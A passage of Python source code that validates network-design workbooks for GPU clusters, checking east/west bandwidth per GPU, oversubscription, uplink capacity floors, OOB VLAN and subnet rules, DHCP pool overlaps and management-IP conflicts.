    renaming a profile and the per-rail/single `gpu_vlan_mode` split. Keying on the
    profile NAME instead would break on the first submission that calls its rails
    something else — the real one already does.
    """
    gpu_vlans = {row['id'] for row in _vlan_rows(wb)
                 if row['vrf'].upper() == _EW_VRF and row['id']}
    return {name for name, vlan, _g in _port_profiles(wb) if vlan and vlan in gpu_vlans}


def _ew_leaf_bandwidth(wb):
    """Per E/W switch: (Gbps toward GPU nodes, Gbps toward E/W spines, unsized?).

    Bandwidth, not link count. A 2:1 link-count ratio at double the uplink speed is 1:1
    in capacity, and counting links would report an oversubscription that does not exist.

    Downlinks are identified by the profile's VRF (see `_ew_profile_names`), so the
    E/W switch is whatever the GPU nodes are actually cabled to — `core` on a collapsed
    arch, `gsl-*` or `gl-*` elsewhere — and the CPU/In-Band links landing on that same
    `core` switch are correctly excluded. Uplinks are role-based, because the leaf-to-
    spine link is an `ISL` profile in the default VRF and carries no E/W VRF marker.

    The third element flags that some E/W link's profile speed could not be read. The
    caller must then stay silent: an unsized link counted as 0 Gbps manufactures a
    shortfall out of a cell the workbook simply did not fill in.
    """
    down, up = {}, {}
    if 'Wire Map' not in wb.sheetnames:
        return down, up, False
    wm = wb['Wire Map']
    header = [str(c.value or '').strip() for c in wm[1]]
    for name in ('System Name (A)', 'System Name (B)', 'Network Profile'):
        if name not in header:
            return down, up, False
    c_a = header.index('System Name (A)')
    c_b = header.index('System Name (B)')
    c_prof = header.index('Network Profile')

    speeds = _profile_speeds(wb)
    ew_profiles = _ew_profile_names(wb)
    unsized = False
    links = []
    for row in wm.iter_rows(min_row=2, values_only=True):
        a, b = str(row[c_a] or '').strip(), str(row[c_b] or '').strip()
        if a and b:
            links.append((a, b, str(row[c_prof] or '').strip()))

    # Pass 1 — downlinks. An E/W-profile link with a GPU node on one end; the other
    # end is the E/W switch, whatever it is called.
    for a, b, profile in links:
        if profile not in ew_profiles:
            continue
        role_a, role_b = canonical_category('', a), canonical_category('', b)
        if role_a == 'gpu' and role_b != 'gpu':
            switch = b
        elif role_b == 'gpu' and role_a != 'gpu':
            switch = a
        else:
            continue
        gbps = speeds.get(profile)
        if gbps is None:
            unsized = True
            continue
        down[switch] = down.get(switch, 0) + gbps

    # Pass 2 — uplinks, from a switch pass 1 identified toward an E/W spine.
    for a, b, profile in links:
        role_a, role_b = canonical_category('', a), canonical_category('', b)
        if a in down and role_b in _EW_SPINE_ROLES:
            leaf = a
        elif b in down and role_a in _EW_SPINE_ROLES:
            leaf = b
        else:
            continue
        gbps = speeds.get(profile)
        if gbps is None:
            unsized = True
            continue
        up[leaf] = up.get(leaf, 0) + gbps
    return down, up, unsized


def validate_ew_uses_private_ips(wb, settings, result):
    """DRB Guidelines slide 12: E/W server-to-server must use private IPs only."""
    for bad in _ew_subnets_are_private(_ew_vlan_subnets(wb)):
        result.warn(
            "VLANs & Profiles",
            f"E/W subnet {bad} is not a private (RFC1918) range. The DRB "
            f"guidelines require private IP addresses with no public IPs used "
            f"internally for server-to-server communication on the E/W network.")


def validate_ew_bandwidth_per_gpu(wb, settings, result):
    """DRB Guidelines slide 10: average E/W bandwidth must be >= 200 Gbps per GPU.

    Verbatim: "If positioning RA for machine learning and AI training, average E/W
    network bandwidth shouldn't be lower than 200Gbps per GPU". Every ERA architecture
    is positioned for AI training, so the condition always holds here.

    Model-derived on both sides of the ratio: the wired E/W bandwidth comes from the
    workbook's own profiles, and the GPU count from `gpus_per_su` in the arch model
    times the SU count on the Nodes tab — the same denominator
    `validate_uplink_bandwidth_floors` uses, so the two per-GPU figures in a report
    cannot disagree about how many GPUs there are.

    Use the calculated per-GPU ratio. Both 2-4-3-200 (2 x 400G / 4 GPUs)
    and 2-8-5-200 (4 x 400G / 8 GPUs) are 200 Gbps/GPU, matching their
    labels. Compare strictly below the floor so a design exactly at the
    threshold does not warn.

    WARNING, not error, matching `validate_uplink_bandwidth_floors` — the guides state
    a minimum, and promoting any of these to a hard failure is a deliberate decision
    taken across all of them at once, not backdoored in here.
    """
    if load_arch_model is None:
        return  # public distribution: data-models/ is absent
    arch = str((settings or {}).get('architecture') or '').strip()
    if not arch:
        return
    try:
        model = load_arch_model(arch)
    except ModelError:
        return  # already reported by validate_switch_layout_ports

    su = _su_count(wb)
    gpus_per_su = (model or {}).get('gpus_per_su')
    if not su or not gpus_per_su:
        return
    total_gpus = su * int(gpus_per_su)

    down, _up, unsized = _ew_leaf_bandwidth(wb)
    if unsized or not down:
        # No E/W fabric resolved, or a profile with an unreadable Speed cell. Either
        # way the average is unknown, and "unknown" must not render as "zero".
        return

    aggregate = sum(down.values())
    per_gpu = aggregate / total_gpus
    if per_gpu + 1e-9 < _EW_MIN_GBPS_PER_GPU:
        result.warn(
            "Wire Map",
            f"Average E/W bandwidth is below the DRB floor for {arch} at {su} SU: "
            f"{aggregate}G wired across {total_gpus} GPUs = {per_gpu:.2f} Gb/GPU, but "
            f"the guidelines require at least {_EW_MIN_GBPS_PER_GPU} Gb/GPU for an RA "
            f"positioned for AI training. Either the GPU fabric is under-cabled or "
            f"E/W links are wired under a profile that is not in the {_EW_VRF} VRF.")


def validate_ew_not_oversubscribed(wb, settings, result):
    """DRB Guidelines slide 12: the E/W network must not be oversubscribed.

    Only meaningful once an E/W spine tier exists. In a collapsed topology every leaf
    port is either a downlink or a peer ISL, so the ratio is undefined and this check
    stays silent rather than inventing a verdict — which is the shape of every
    single-SU design we ship.

    Over-provisioning is legal and is not reported: the criterion is "no
    oversubscription ratio", not "exactly 1:1".
    """
    down, up, unsized = _ew_leaf_bandwidth(wb)
    if unsized or not up:
        return
    for leaf in sorted(down):
        d, u = down[leaf], up.get(leaf, 0)
        if u < d:
            ratio = (f"{d / u:.2f}:1" if u else
                     "no uplinks at all, while its peers have some")
            result.warn(
                "Wire Map",
                f"E/W leaf {leaf} is oversubscribed: {d}G toward GPU nodes vs "
                f"{u}G toward the E/W spine ({ratio}). The DRB guidelines "
                f"require no oversubscription ratio on the E/W network.")


# Profile-name aliases for the uplink-capacity floors: {canonical: (fallback, ...)}.
#
# Workbooks built from a pre-ADR-0047 template may wire the storage attachment under
# either name. Our own `public-v6.0.4` default shipped BOTH `Storage` and `Storage
# Uplink` as L2 trunks on VLAN 500 and cabled the storage nodes under `Storage Uplink`;
# an OEM who picked the other name wired the same topology to the same switch ports.
# Scoring the alias as zero reported "0 x 200G" -- which reads as "no storage at all"
# when the real finding was a capacity shortfall on links that are plainly there.
_PROFILE_ALIASES = {
    'Storage Uplink': ('Storage',),
}


def resolve_wired_profile(wired, label):
    """(links, effective_label) for `label`, falling back to a known alias.

    An exact match always wins, so a workbook that wires both names is scored on the
    canonical one and the alias never inflates it. Only a canonical profile with no
    wired links consults the alias list.
    """
    if wired.get(label):
        return wired[label], label
    for alt in _PROFILE_ALIASES.get(label, ()):
        if wired.get(alt):
            return wired[alt], alt
    return 0, label


def validate_uplink_bandwidth_floors(wb, settings, result):
    """External uplink capacity must meet the ERA per-GPU floors.

    ERA-00008/00010/00011/00012/00016 all state the same two minimums, verbatim
    and at every published scale point:

      "network connections towards the customers' network ... designed to
       provide at least 25Gb of bandwidth per GPU"
      "network connections for storage attachment ... at least 12.5Gb of
       bandwidth per GPU"

    These are CLUSTER-LEVEL AGGREGATE floors, not per-node cabling. The guides
    express them as a count of shared uplinks sized against the cluster's total
    GPU count, which is exactly why storage is external (ADR-0047): the floor
    governs what the fabric provisions *toward* storage, not what any node is
    cabled with. Read per node they reproduce none of the published designs.

        aggregate_gbps = wired_uplinks x per_link_speed
        floor          = minimum_gbps_per_gpu x total_GPUs

    The floors come from the model (`network.uplink_capacity`). The per-link
    speed is the OEM's DEPLOYED breakout, read from the workbook's Port Profiles
    Lanes column (ADR-0040: `lanes x 100G`), so an OEM who broke a port out
    slower than the RA is credited at what they wired — an Edge Uplink at
    breakout-8/lanes-1 counts as 100G, not the RA's 200G. Falls back to the
    model `network.port_profiles` speed only when the workbook omits Lanes.

    WARNING, not error. ADR-0047 explicitly leaves the gate-vs-warn decision
    open, and the floors are "at least" minimums that some archs exceed by
    design (2-4-3-200 ships 18.75 / 37.50). Over-provisioning is legal and is
    not reported; only a shortfall is. Promoting this to a hard failure is a
    deliberate follow-up, not something to backdoor in here.
    """
    if load_arch_model is None:
        return  # public distribution: data-models/ is absent
    if 'Wire Map' not in wb.sheetnames:
        return
    arch = str((settings or {}).get('architecture') or '').strip()
    if not arch:
        return
    try:
        model = load_arch_model(arch)
    except ModelError:
        return  # already reported by validate_switch_layout_ports

    su = _su_count(wb)
    gpus_per_su = (model or {}).get('gpus_per_su')
    if not su or not gpus_per_su:
        return
    total_gpus = su * int(gpus_per_su)

    network = (model or {}).get('network') or {}
    policies = network.get('uplink_capacity') or {}
    profiles = network.get('port_profiles') or {}
    if not policies:
        return

    wm = wb['Wire Map']
    header = [str(c.value or '').strip() for c in wm[1]]
    if 'Network Profile' not in header:
        return
    c_prof = header.index('Network Profile')
    wired = {}
    for row in wm.iter_rows(min_row=2, values_only=True):
        name = str(row[c_prof] or '').strip()
        if name:
            wired[name] = wired.get(name, 0) + 1

    deployed = _deployed_link_gbps(wb)
    for role, policy in sorted(policies.items()):
        floor_per_gpu = policy.get('minimum_gbps_per_gpu')
        profile = profiles.get(policy.get('profile') or role) or {}
        label = profile.get('profile_name')
        speed = str(profile.get('speed') or '').strip()
        m = re.match(r'^(\d+)G$', speed)
        if floor_per_gpu is None or not label:
            continue
        # Per-link speed: the OEM's DEPLOYED breakout (ADR-0040 lanes x 100G) when the
        # workbook declares Lanes, else the model profile speed. Crediting the model
        # speed over-credits an OEM who broke the port out slower than the RA — e.g.
        # an Edge Uplink at breakout-8/lanes-1 (100G) vs the RA exit's 200G, which
        # hid half the exit shortfall.
        links, eff_label = resolve_wired_profile(wired, label)
        per_link = deployed.get(eff_label)
        if per_link is None:
            per_link = deployed.get(label)
        if per_link is None:
            if not m:
                continue
            per_link = int(m.group(1))
        aggregate = links * per_link
        required = float(floor_per_gpu) * total_gpus
        if aggregate + 1e-9 < required:
            have = aggregate / total_gpus if total_gpus else 0
            result.warn(
                "Wire Map",
                f"{label} capacity is below the ERA floor for {arch} at {su} SU: "
                f"{links} x {per_link}G = {aggregate}G across {total_gpus} GPUs "
                f"= {have:.2f} Gb/GPU, but the guides require at least "
                f"{floor_per_gpu} Gb/GPU ({required:.0f}G aggregate). Add "
                f"{-(-int(required - aggregate) // per_link)} more {label} "
                f"link(s), or correct the Wire Map if they are wired under a "
                f"different profile name."
                + ("" if eff_label == label else
                   f" Counted {links} link(s) wired as '{eff_label}', which this "
                   f"architecture's template shipped as an interchangeable name for "
                   f"'{label}'."))


def _su_count(wb):
    """Number of distinct `su-NN-` scalable units named on the Nodes sheet."""
    if 'Nodes' not in wb.sheetnames:
        return None
    sus = set()
    for row in wb['Nodes'].iter_rows(min_row=2, values_only=True):
        if not row or len(row) < 2 or not row[1]:
            continue
        m = re.match(r'su-(\d+)', str(row[1]).strip(), re.IGNORECASE)
        if m:
            sus.add(m.group(1))
    return len(sus) or None


def _nodes_switch_functions(wb):
    """{switch name: lowercased Function} from the Nodes sheet.

    Columns are resolved BY HEADER NAME, not by position. ADR-0028 inserted an
    `OOB VLAN` column at index 2, which shifted `Type` from index 2 to 3. Code
    that hardcoded `row[3] == 'switch'` therefore matched nothing on any
    pre-ADR-0028 workbook — including the ones the public release emits and the
    ones OEM partners submit for endorsement.

    The failure was silent and worse than no check: every switch resolved to
    `''`, the `_NS_FABRIC_ISL_FUNCTIONS` filter dropped every ISL end, and the
    link-count check reported "Wire Map wires 0" on a fabric wiring 142 ISL
    rows — a fabricated under-cabling finding against a workbook that had
    already passed a full 5-phase validate-all. See ERA-81.

    `Function` and `Name` are index 0/1 in both schemas, so they are only used
    as a fallback when the header row is missing or unrecognisable.
    """
    if 'Nodes' not in wb.sheetnames:
        return {}
    ws = wb['Nodes']
    header = [str(c.value or '').strip().lower() for c in ws[1]]

    def col(label, fallback):
        try:
            return header.index(label)
        except ValueError:
            return fallback

    i_fn, i_name, i_type = col('function', 0), col('name', 1), col('type', None)
    functions = {}
    for row in ws.iter_rows(min_row=2, values_only=True):
        if not row:
            continue
        need = max(i for i in (i_fn, i_name, i_type) if i is not None)
        if len(row) <= need:
            continue
        fn, nm = row[i_fn], row[i_name]
        if not fn or not nm:
            continue
        # Without a resolvable Type column, fall back to accepting the row:
        # a wrong-but-present mapping beats silently classifying nothing.
        if i_type is not None and str(row[i_type] or '').strip().lower() != 'switch':
            continue
        functions[str(nm).strip()] = str(fn).strip().lower()
    return functions


def _switch_function(wb, name):
    """Nodes-sheet Function for a switch, lowercased ('' when unknown)."""
    cache = getattr(wb, '_era_fn_cache', None)
    if cache is None:
        cache = _nodes_switch_functions(wb)
        try:
            wb._era_fn_cache = cache
        except AttributeError:
            pass
    return cache.get(name, '')


def validate_cross_sheet_data(settings, parsed_nodes, parsed_vlans, result,
                              ext_storage_names=None, oob_dhcp_clients=0):
    """Cross-validate data between Settings, Nodes, and VLANs sheets.

    The mgmt_subnets-based node-IP-containment and VLAN-overlap checks that
    used to live here were removed with mgmt_subnets itself. This
    is the OOB-VLAN-based replacement, built on the same
    resolve_oob_vlans() mapping the topology/inventory generator uses:

      a. VLAN-id collision — an id can't be both an OOB VLAN (VRF=OOB) and
         a non-OOB VLAN.
      b. Invalid OOB-VLAN reference — an OOB switch's Nodes-tab 'OOB VLAN'
         value must name a real VRF=OOB VLAN.
      c. Device mgmt IP within an OOB VLAN subnet (hard-fail, ERA-41) — a
         mgmt IP outside every OOB subnet is unreachable. Replaces the
         mgmt_subnets-based node-IP-containment check.
      d. Multiple distinct OOB VLAN subnets require L3 OOB.
      e. ERA-256 (ADR-0184): exactly one OOB VLAN, numbered 200, in every
         oob_uplink_mode, Air or physical.
    """
    oob_nodes = [
        n for n in parsed_nodes
        if canonical_category(n.get('function'), n.get('name')) == 'oob-switch'
    ]
    mapping = resolve_oob_vlans(parsed_vlans, oob_nodes)

    # (a) VLAN-id collision: an id used by both an OOB and a non-OOB VLAN.
    oob_ids = {int(v['id']) for v in mapping['oob_vlans']}
    non_oob_ids = {
        int(v['id']) for v in parsed_vlans
        if str(v.get('vrf', '')).upper() != 'OOB'
        and str(v.get('id', '')).strip().lstrip('-').isdigit()
    }
    for vid in oob_ids & non_oob_ids:
        result.error(
            "VLANs & Profiles",
            f"VLAN id {vid} is used by both an OOB and a non-OOB VLAN; "
            f"OOB VLAN ids must be unique.")

    # (b) Invalid OOB-VLAN reference: OOB switch names an OOB VLAN id that
    # doesn't resolve to a real VRF=OOB VLAN. A blank 'OOB VLAN' cell is only
    # valid when there is exactly one OOB VLAN to default to (resolve_oob_vlans
    # sets default_vlan_id in that case); with zero or >1 OOB VLANs, a blank
    # cell resolves to None and must be flagged too, otherwise the switch's
    # SVI silently drops with no error.
    for node in oob_nodes:
        raw = str(node.get('oob_vlan', '') or '').strip()
        name = node.get('name')
        if mapping['vlan_by_switch'].get(name) is not None:
            continue
        if raw:
            result.error(
                "Nodes",
                f"OOB switch {name} names OOB VLAN '{raw}', which is not "
                f"a VRF-OOB VLAN in 'VLANs & Profiles'.")
        elif mapping['default_vlan_id'] is None:
            result.error(
                "Nodes",
                f"OOB switch {name} must name an OOB VLAN in its 'OOB VLAN' "
                f"column when more than one OOB VLAN exists.")

    # (c) Device mgmt IP within an OOB VLAN subnet (hard-fail, ERA-41). A mgmt
    # IP outside every OOB subnet is unreachable (surfaced live in the field:
    # storage-07 assigned .160, outside the declared /27 → server unreachable).
    # Only runs when at least one OOB VLAN subnet resolved — otherwise there's
    # nothing to check against (and every device would spuriously fail).
    oob_nets = []
    for subnet in mapping['subnets']:
        try:
            oob_nets.append(ipaddress.IPv4Network(subnet, strict=False))
        except ValueError:
            continue  # malformed subnet already reported elsewhere
    # A SWITCH may instead be addressed on the air-mgmt plane: that is the
    # plane its eth0 actually lands on, and the one `ansible_host` targets
    # (excel_parser.py assigns switch eth0 IPs across it). So a switch is
    # reachable if its mgmt IP is inside an OOB VLAN subnet OR inside
    # air_mgmt_subnet. This preserves ADR-0041's intent — the question is
    # "is this device reachable", not "is it on the OOB plane specifically" —
    # while letting a brownfield operator pin the real addresses their
    # switches already answer on. A switch outside BOTH planes still fails.
    _air_net = None
    _air_subnet_str = (settings or {}).get('air_mgmt_subnet') or DEFAULT_AIR_MGMT_SUBNET
    try:
        _air_net = ipaddress.IPv4Network(str(_air_subnet_str).strip(), strict=False)
    except ValueError:
        _air_net = None  # malformed CIDR already reported by _validate_air_mgmt_overlap

    if oob_nets:
        nets_str = ', '.join(str(n) for n in oob_nets)
        for n in parsed_nodes:
            category = canonical_category(n.get('function'), n.get('name'))
            if category in _OOB_SUBNET_EXEMPT_CATEGORIES:
                continue
            ip_str = n.get('ip')
            if not ip_str:
                continue
            try:
                addr = ipaddress.IPv4Address(ip_str)
            except ValueError:
                continue  # malformed IP already reported elsewhere
            if any(addr in net for net in oob_nets):
                continue
            is_switch_cat = category in _SWITCH_CATEGORIES
            if is_switch_cat and _air_net is not None and addr in _air_net:
                continue  # operator-pinned on the air-mgmt plane — reachable
            _planes = nets_str
            if is_switch_cat and _air_net is not None:
                _planes = f"{nets_str}, or the air-mgmt subnet {_air_net}"
            result.error(
                "Cross-sheet",
                f"Node {n.get('function')} "
                f"({result.at('Nodes', n.get('row'), n.get('ip_col'))}): mgmt "
                f"IP {ip_str} is not within any OOB VLAN subnet "
                f"({_planes}). It would be unreachable — assign an IP "
                f"inside the node's OOB subnet, or widen the subnet.")

    # (d) Distinct OOB subnets require L3 OOB.
    mode = str(settings.get('oob_uplink_mode', 'l2') or 'l2').strip().lower()
    if len(mapping['subnets']) > 1 and mode != 'l3':
        result.error(
            "VLANs & Profiles",
            "Multiple distinct OOB VLAN subnets require L3 OOB (set "
            "oob_uplink_mode = l3). A single shared OOB subnet is the "
            "only L2-OOB option.")

    # (e) ERA-256 / ADR-0184: oob_nvue_cli.j2 binds the bridge, VNI and SVI to
    # literal VLAN 200 while the access ports follow `oob_access_vlan`, and the
    # Air host renderer and the OOB DHCP planner assume one OOB subnet. Any
    # other layout renders inconsistently, whatever oob_uplink_mode or
    # deploy_in_air says, so reject it until v10 supports it.
    access = {n.get('name'): oob_access_vlan(n, parsed_vlans) for n in oob_nodes}
    off_template = {name: vid for name, vid in access.items() if vid != OOB_TEMPLATE_VLAN}
    oob_vlan_ids = sorted(oob_ids)
    if (len(mapping['oob_vlans']) > 1 or len(mapping['subnets']) > 1
            or off_template or any(v != OOB_TEMPLATE_VLAN for v in oob_vlan_ids)):
        subnets = sorted({str(v.get('subnet')) for v in mapping['oob_vlans'] if v.get('subnet')})
        detail = ''
        if off_template:
            detail = ' Access VLAN per OOB switch: ' + ', '.join(
                f"{name} {vid}" for name, vid in sorted(access.items())) + '.'
        result.error(
            "VLANs & Profiles",
            f"OOB VLAN(s) {', '.join(str(v) for v in oob_vlan_ids) or 'none'} "
            f"(subnet(s) {', '.join(subnets) or 'none'}): multi-VLAN OOB is not "
            f"supported in this release.{detail} The OOB switch configuration "
            f"puts the bridge, VNI and SVI on VLAN {OOB_TEMPLATE_VLAN} and the "
            f"servers and DHCP use a single OOB subnet. Use exactly one OOB "
            f"VLAN (VRF OOB), numbered {OOB_TEMPLATE_VLAN}, for every OOB "
            f"switch; this applies to L2 and L3 OOB, in Air and on physical "
            f"sites (ADR-0184).")

    # (d2) ERA-138: `ztp_server` is validated as an IP but nothing downstream
    # reads it, in either OOB uplink mode — the OOB-subnet ZTP reservation is
    # always <oob-subnet>+ZTP_SERVER_OCTET (oob_reserved.py) and the inventory
    # `ztp_server_ip` comes from inventory_defaults.yml. Warn when the operator
    # set it to anything else expecting an effect.
    ztp_setting = str((settings or {}).get('ztp_server') or '').strip()
    if ztp_setting and oob_nets and _is_valid_ip(ztp_setting):
        ztp_slots = {str(net.network_address + ZTP_SERVER_OCTET) for net in oob_nets}
        if ztp_setting not in ztp_slots:
            result.warn(
                "Settings",
                f"'ztp_server' = {ztp_setting} has no effect — no generator or "
                f"template reads it (any oob_uplink_mode). The OOB ZTP reservation "
                f"is fixed at {', '.join(sorted(ztp_slots))} (oob_reserved.py "
                f"ZTP_SERVER_OCTET) and inventory `ztp_server_ip` comes from "
                f"inventory_defaults.yml. Clear the cell or leave it at the fixed slot.")

    # (e) OOB subnet capacity (hard-fail, ERA-41). Every host that lands on an
    # OOB subnet must fit: the Active Nodes-tab mgmt IPs inside it plus the
    # auto-derived infra that is NOT in the Nodes tab — gateway (oob-server-01)
    # + dhcp-oob in L2, and additionally external-dhcp/utility/external-conn/
    # ztp_server in L3. Surfaced live in the field: a /27 (30 usable) had to
    # hold 33, so dhcp-oob spilled to a different /27 and servers were
    # unreachable. The infra count tracks oob_reserved_for_mode() minus its 3
    # structural octets (network/.254/.255) — 2 in L2, 6 in L3.
    if oob_nets:
        infra = max(len(oob_reserved_for_mode(mode)) - 3, 0)
        node_addrs = []
        for n in parsed_nodes:
            ip_str = n.get('ip')
            if not ip_str:
                continue
            try:
                node_addrs.append(ipaddress.IPv4Address(ip_str))
            except ValueError:
                continue  # malformed IP already reported elsewhere
        for net in oob_nets:
            usable = net.num_addresses - 2  # minus network + broadcast
            on_subnet = sum(1 for a in node_addrs if a in net)
            required = on_subnet + infra
            if required > usable:
                extra = ("gateway + dhcp-oob + external-dhcp/utility/"
                         "external-conn + ztp_server" if mode == 'l3'
                         else "gateway + dhcp-oob")
                result.error(
                    "VLANs & Profiles",
                    f"OOB subnet {net} holds {usable} usable addresses but the "
                    f"deployment needs {required} ({on_subnet} Nodes-tab mgmt "
                    f"IPs + {infra} auto-derived infra: {extra}). Widen the OOB "
                    f"subnet, or split hosts across multiple OOB VLANs (L3 OOB).")

    # (f) ERA-134: the count above is not enough — 27 nodes + 2 infra fit a
    # /26 arithmetically while the generator still emitted dhcp-oob at
    # network+78 = .206, outside the /26, and every server on the site was
    # unreachable. So the check IS the generator's allocation: run
    # plan_infra_addresses() and report the allocator's own capacity error,
    # which names the subnet, the claimant and the free count.
    if oob_nets:
        try:
            _plan = plan_infra_addresses(settings, parsed_vlans,
                                         _parser_shaped_nodes(parsed_nodes),
                                         {'air_mgmt_subnet': settings.get('air_mgmt_subnet')},
                                         ext_storage_names=ext_storage_names,
                                         oob_dhcp_clients=oob_dhcp_clients)
            _check_oob_dhcp_pools(_plan, oob_dhcp_clients, result)
        except InfraCapacityError as exc:
            net = _parse_cidr(exc.subnet, context="OOB VLAN subnet")
            usable = (ipaddress.IPv4Network(exc.subnet, strict=False).num_addresses - 2
                      if net else '?')
            required = (exc.taken_count + 1) if exc.taken_count is not None else '?'
            result.error(
                "VLANs & Profiles",
                f"OOB/air-mgmt subnet {exc.subnet} holds {usable} usable "
                f"addresses but the deployment needs {required} (Nodes-tab "
                f"mgmt IPs + gateway + switch SVIs + auto-derived infra; no "
                f"free address left for '{exc.claimant}'). Widen the subnet, "
                f"or split hosts across multiple OOB VLANs (L3 OOB).")
        except ValueError as exc:
            result.error("VLANs & Profiles",
                         f"Infrastructure address planning failed: {exc}")


def _check_oob_dhcp_pools(plan, clients, result):
    """Check all planned ranges, even when no dynamic leases are required.

    Air omits physical-only ports but L2 still emits an OOB dnsmasq range.
    Never let that range overlap an assigned or reserved address.
    """
    for plane in plan.get('oob') or []:
        if plane['dhcp_pool'] is None:  # Air L3 serves only air-mgmt.
            continue
        ranges = [plane['dhcp_pool'], *plane.get('dhcp_extra_ranges', [])]
        size = 0
        previous_end = None
        for start, end in sorted(ranges, key=lambda r: ipaddress.IPv4Address(r[0])):
            lo, hi = ipaddress.IPv4Address(start), ipaddress.IPv4Address(end)
            if previous_end is not None and lo <= previous_end:
                result.error("VLANs & Profiles", f"OOB DHCP ranges overlap on {plane['subnet']} at {start}.")
                break
            previous_end = hi
            clashes = sorted((a for a in plane.get('taken') or []
                              if lo <= ipaddress.IPv4Address(a) <= hi),
                             key=ipaddress.IPv4Address)
            if clashes:
                result.error(
                    "VLANs & Profiles",
                    f"OOB DHCP pool {start}-{end} on {plane['subnet']} contains "
                    f"{len(clashes)} static/reserved address(es) (first: "
                    f"{clashes[0]}). Check OOB reservations (ADR-0112).")
                break
            size += pool_size((start, end))
        else:
            if size < clients:
                label = f"{start}-{end}" if len(ranges) == 1 else f"across {len(ranges)} ranges"
                result.error(
                    "VLANs & Profiles",
                    f"OOB DHCP pool {label} on {plane['subnet']} holds "
                    f"{size} addresses but the Wiremap cables {clients} OOB DHCP "
                    f"clients (Display in Air = No rows on OOB switches). Check "
                    f"address assignments and OOB capacity (ADR-0112).")


def _parser_shaped_nodes(parsed_nodes):
    """Re-shape the validator's Nodes-tab rows into the dicts
    ``excel_parser.parse_nodes`` produces, so the validator can run the
    generator's own ``plan_infra_addresses`` instead of a parallel model."""
    out = []
    for n in parsed_nodes:
        role = str(n.get('function') or '').strip()
        name = n.get('name') or role
        if n.get('is_air_documentary'):
            status = 'Air'
        elif n.get('enabled', True):
            status = 'Active'
        else:
            status = 'Disabled'
        out.append({
            'role': role,
            'name': name,
            'category': canonical_category(role, name),
            'index': 0,
            'status': status,
            'mgmt_ip': n.get('ip') or '',
            'prefix': n.get('prefix') or 24,
            'gateway': n.get('gateway') or '',
            'oob_vlan': n.get('oob_vlan') or '',
            'oob_svi': n.get('oob_svi'),
        })
    return out


def _validate_air_mgmt_overlap(air_mgmt_subnet, oob_subnets, result):
    """The air-mgmt subnet (Air_Only "Air Management Subnet") and the OOB
    VLAN subnet(s) (VLANs & Profiles, VRF=OOB) must be disjoint — Air
    virtual-node IPs and OOB switch management IPs collide otherwise. Lives
    here (not validate_settings) because air_mgmt_subnet is authored on the
    Air_Only sheet, and the OOB VLAN subnets require the Nodes + VLANs sheets
    to be parsed first — both only resolved later in
    validate_excel().
    """
    if not air_mgmt_subnet or not str(air_mgmt_subnet).strip():
        return
    try:
        air_net = ipaddress.IPv4Network(str(air_mgmt_subnet).strip(), strict=False)
    except ValueError:
        result.error("Air_Only", f"Invalid air_mgmt_subnet CIDR: '{air_mgmt_subnet}'")
        return
    for part in (oob_subnets or []):
        part = str(part).strip()
        if not part:
            continue
        try:
            mnet = ipaddress.IPv4Network(part, strict=False)
        except ValueError:
            continue  # malformed OOB VLAN subnet already reported elsewhere
        if air_net.overlaps(mnet):
            result.error("Air_Only",
                         f"air_mgmt_subnet '{air_mgmt_subnet}' overlaps with "
                         f"OOB VLAN subnet '{mnet}'. These must be disjoint — "
                         f"Air virtual node IPs vs. OOB switch management IPs "
                         f"collide otherwise.")


def validate_ldap_servers_plane(settings, result):
    """ERA-93: catch an `ldap_servers` pre-fill left on the default air-mgmt plane.

    Every shipped workbook pre-fills `ldap_servers = 172.20.0.78` — the
    `utility` jump on the default air-mgmt subnet. That is a helpful default
    only while the plane IS the default. Move `air_mgmt_subnet` and the
    pre-fill silently points at an address on a network the deployment does not
    have; nothing complains, because the value is a syntactically valid IP.

    Inert wherever `ldap.enabled` is false, which is why it has never bitten —
    but it is a live trap for the first deployment that enables LDAP on a moved
    subnet, so it is reported when (and only when) both conditions hold.
    """
    settings = settings or {}
    if str(settings.get('ldap_enabled', '') or '').strip().lower() not in ('yes', 'true', '1'):
        return

    declared = str(settings.get('air_mgmt_subnet') or '').strip()
    if not declared:
        return
    try:
        declared_net = ipaddress.IPv4Network(declared, strict=False)
        default_net = ipaddress.IPv4Network(DEFAULT_AIR_MGMT_SUBNET)
    except ValueError:
        return  # a malformed CIDR is reported by its own gate
    if declared_net == default_net:
        return

    for part in str(settings.get('ldap_servers') or '').split(','):
        part = part.strip()
        if not part:
            continue
        try:
            addr = ipaddress.IPv4Address(part.split('/')[0])
        except ValueError:
            continue  # invalid IPs are reported by validate_settings
        if addr in default_net and addr not in declared_net:
            result.error(
                "Settings",
                f"ldap_servers contains {part}, which is on the DEFAULT "
                f"air-mgmt subnet ({DEFAULT_AIR_MGMT_SUBNET}), but this "
                f"deployment declares air_mgmt_subnet {declared}. That address "
                f"does not exist here — the shipped template pre-fills the "
                f"utility jump's default address and it was not updated when "
                f"the plane moved. With ldap_enabled=Yes the switches will ship "
                f"pointing at an unreachable LDAP server."
            )


def validate_oob_mgmt_ip_collisions(parsed_nodes, result, settings=None,
                                    oob_subnets=None, parsed_vlans=None,
                                    ext_storage_names=None):
    """Hard gate against silent mgmt-IP collisions on either management plane.

    ERA-93: `oob_subnets` is the list of OOB VLAN subnets the workbook actually
    declares. This gate used to assume 192.168.200.0/24, so on a brownfield
    workbook every claim fell outside the registry's view and the check passed
    while inspecting nothing — it was structurally unable to see ERA-92. Passing
    the declared subnets is what lets it fail on a real input.

    OOB plane (192.168.200.0/24 by default, matching production VLAN 200): no two hosts
    may share a mgmt IP, and no Nodes-tab host may land on an octet reserved
    for Air infrastructure. The reserved set is OOB-mode-aware — L3 reserves the
    EXIT-VRF trio (external-dhcp .77 / utility .78 / external-conn .79); L2 (the
    default) does not, since those nodes don't exist there. A duplicate triggers
    an ARP/DAD war and ~60% packet loss to the colliding host — surfacing only
    at validate-servers time as an unexplained "hang". Root-caused 2026-06-24 on
    2-8-9-400/maxscale (L3) where a server and the L3-OOB jump (utility) both
    landed on .200.78.

    Air-mgmt plane (the Air_Only "Air Management Subnet", default 172.20.0.0/24):
    this /24 is reserved end-to-end for auto-assigned switch eth0 IPs plus the
    fixed L3-trio / SVI octets, so a Nodes-tab host must NEVER land here — it
    would silently collide with a switch eth0 the operator can't see. Both fail
    loudly at validate-excel time instead. See oob_reserved.py.
    """
    claims = []
    switch_claims = []
    for node in parsed_nodes:
        if not node.get('ip'):
            continue
        label = f"{node.get('function') or node.get('name') or '?'} (row {node.get('row')})"
        claims.append((label, node['ip']))
